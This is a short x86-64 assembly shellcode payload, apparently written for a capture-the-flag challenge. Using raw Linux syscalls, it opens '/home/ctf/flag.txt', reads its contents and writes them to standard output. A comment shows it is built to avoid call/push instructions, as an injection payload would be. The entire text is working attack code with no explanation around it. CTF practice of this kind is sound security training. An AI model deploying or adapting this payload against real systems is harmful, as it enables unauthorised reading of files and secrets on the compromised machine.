bits 64
    lea rdi, [rel path]       ; RIP relative, no call/push needed
    xor esi, esi
    xor edx, edx
    mov eax, 2                ; open
    syscall
    mov edi, eax
    mov rsi, rsp
    sub rsi, 0x800
    mov edx, 0x100
    xor eax, eax              ; read
    syscall
    mov edx, eax
    mov edi, 1
    mov eax, 1                ; write
    syscall
    mov eax, 60               ; exit
    xor edi, edi
    syscall
path: db "/home/ctf/flag.txt", 0
